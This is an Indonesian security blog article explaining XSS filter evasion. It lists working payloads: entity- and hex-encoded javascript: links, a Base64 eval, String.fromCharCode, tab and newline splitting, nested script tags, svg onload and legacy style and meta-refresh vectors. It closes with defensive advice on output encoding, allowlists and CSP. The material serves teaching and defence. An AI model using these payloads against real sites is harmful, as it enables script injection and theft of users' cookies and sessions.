---
title: XSS Filter Evasion | Tegal1337
date: '2019-11-13T17:43:00+07:00'
lastmod: '2026-12-14T03:00:00+07:00'
url: /xss-filter-evasion-tegal1337/
author: Danang Avan Maulana
categories:
- Security Tips
- XSS
tags: []
description: Teknik XSS filter evasion untuk melewati filter Cross-Site Scripting, seperti encoding karakter, whitespace, manipulasi tag, dan vektor lama, serta cara melindungi web dengan benar.
wp_id: 2672
authors:
- dalpan
---

**XSS filter evasion** adalah berbagai metode yang dipakai penyerang untuk melewati filter [XSS (Cross-Site Scripting)](/mengenal-xss-cross-site-scripting-tegal1337/). Ada banyak cara menyisipkan kode JavaScript ke halaman web yang dijalankan di browser pengguna. Penyerang tidak hanya harus menemukan kerentanan di aplikasi, tetapi juga harus lolos dari validasi input yang dilakukan aplikasi dan server. Di artikel ini saya membahas beberapa teknik bypass filter XSS dan cara melindungi web dari serangan ini, supaya web kita bisa lebih aman.

[![](xss-2c871c.jpg)](xss-2c871c.jpg)

**Apa itu XSS filter dan kapan digunakan?**

Sebelum membahas teknik bypass, mari pahami dulu konsep filter XSS. Di tingkat aplikasi, validasi input dilakukan untuk mendeteksi dan mencegah injeksi kode. Penyaringan bisa dilakukan di browser atau saat pemrosesan di sisi server.

Umumnya filter mencari pola payload XSS, misalnya tag `<script>`, dengan *regular expression* (regex) atau daftar hitam (*blacklist*) string tertentu. Jika kode yang berpotensi berbahaya ditemukan, filter bisa memblokir seluruh request atau hanya membuang bagian yang mencurigakan.

Filter XSS bawaan browser (seperti XSS Auditor di Chrome dan XSS filter di Internet Explorer) dulu hanya menangani *reflected XSS*, yaitu ketika kode yang disuntikkan langsung dipantulkan di respons. Filter ini tidak dirancang untuk menangani *stored XSS* maupun *DOM-based XSS*. Kini filter bawaan tersebut sudah dihapus dari browser modern, karena sering bisa dilewati dan justru bisa disalahgunakan. Perlindungan sepenuhnya menjadi tanggung jawab aplikasi.

**Bagaimana penyerang melewati filter XSS?**

Filter memang mempersulit serangan, karena payload yang disuntikkan harus lolos dari pengecekan. Tapi filter berbasis daftar hitam hanya mengenali pola yang sudah diketahui. Penyerang tinggal mencari cara lain menulis kode yang sama, yang tetap dipahami browser tapi tidak dikenali filter.

**Contoh teknik bypass filter XSS**

**Character Encoding Tricks**

Untuk melewati filter yang mencari string mencurigakan, penyerang bisa menulis karakter dalam berbagai bentuk *encoding*.

Sebagian atau semua karakter ditulis sebagai *HTML entity* desimal, untuk melewati filter yang mencari string seperti `javascript:`:

```
<a href="&#106;avascript:alert('Successful XSS')">Click this link!</a>
```

Memakai *HTML entity* heksadesimal, untuk melewati filter yang hanya mengenali entity desimal:

```
<a href="&#x6A;avascript:alert(document.cookie)">Click this link!</a>
```

Menyamarkan payload dengan Base64:

```
<body onload="eval(atob('YWxlcnQoJ1N1Y2Nlc3NmdWwgWFNTJyk='))">
```

Entity dengan angka nol di depan dan tanpa titik koma, yang tetap dipahami browser:

```
<a href="&#x6A;avascript&#0000058&#0000097lert('Successful XSS')">Click this link!</a>
```

Memakai event handler dan `String.fromCharCode` agar tidak ada string mencurigakan yang terbaca langsung:

```
<iframe src=# onmouseover=alert(String.fromCharCode(88,83,83))></iframe>
```

**Whitespace Embedding**

Karakter tab di dalam skema URL dulu diabaikan oleh sebagian browser lama (tidak berlaku di browser modern):

```
<img src="java    script:al ert('Successful XSS')">
```

Tab yang ditulis sebagai entity:

```
<img src="java&#x09;script:al&#x09;ert('Successful XSS')">
```

Sama seperti tab, karakter baris baru di dalam skema URL juga diabaikan oleh parser URL:

```
<a href="jav&#x0A;a
script:&#x0A;ale&#x0Drt;('Successful
XSS')">Visit google.com</a>
```

**Tag manipulation**

Jika filter hanya memindai sekali lalu menghapus tag tertentu seperti `<script>`, tag bisa disusun sedemikian rupa sehingga hasil penghapusannya justru membentuk tag yang utuh:

```
<scr<script>ipt>document.write("Successful XSS")</scr<script>ipt>
```

Memakai garis miring sebagai pengganti spasi, untuk melewati filter yang mencari pola dengan spasi:

```
<img/src="funny.jpg"onload=&#x6A;avascript:eval(alert('Successful&#32XSS'))>
```

Contoh lain tanpa spasi ([memakai tag SVG](/bug-bounty-xss-file-upload-vulnerability/)):

```
<svg/onload=alert('XSS')>
```

**Legacy Methods**

Terakhir, berikut beberapa vektor lama yang sudah ditolak oleh sebagian besar browser modern, tapi masih berguna untuk memahami pola dan menguji aplikasi lama:

Manipulasi *background image*:

```
<body background="javascript:alert('Successful XSS')">
```

Atau lewat atribut `style`:

```
<div style="background-image:url(javascript:alert('Successful XSS'))">
```

Gambar tanpa tag `<img>`:

```
<input type="image" src="javascript:alert('Successful XSS')">
```

Redirect memakai tag meta:

```
<meta http-equiv="refresh" content="0;url=data:text/html;base64,PHNjcmlwdD5hbGVydCgnWFNTJyk8L3NjcmlwdD4K">
```

**Bagaimana melindungi web dari XSS?**

Contoh-contoh di atas menunjukkan bahwa menyaring ratusan variasi payload jelas bukan solusi. Filter tidak mencegah XSS, hanya mempersulitnya.

Perlindungan yang benar:

- **Encode output sesuai konteks** (HTML, atribut, JavaScript, URL) setiap kali menampilkan data dari pengguna. Template engine modern dengan *auto-escaping* sangat membantu.
- **Validasi input dengan daftar yang diizinkan** (*allowlist*), misalnya hanya mengizinkan skema `http:` dan `https:` untuk URL.
- **Pasang Content Security Policy (CSP)** yang dikonfigurasi dengan benar sebagai lapisan pertahanan tambahan.
- **Uji aplikasi sendiri** secara rutin, baik manual maupun dengan *vulnerability scanner*.

(Tegal1337)
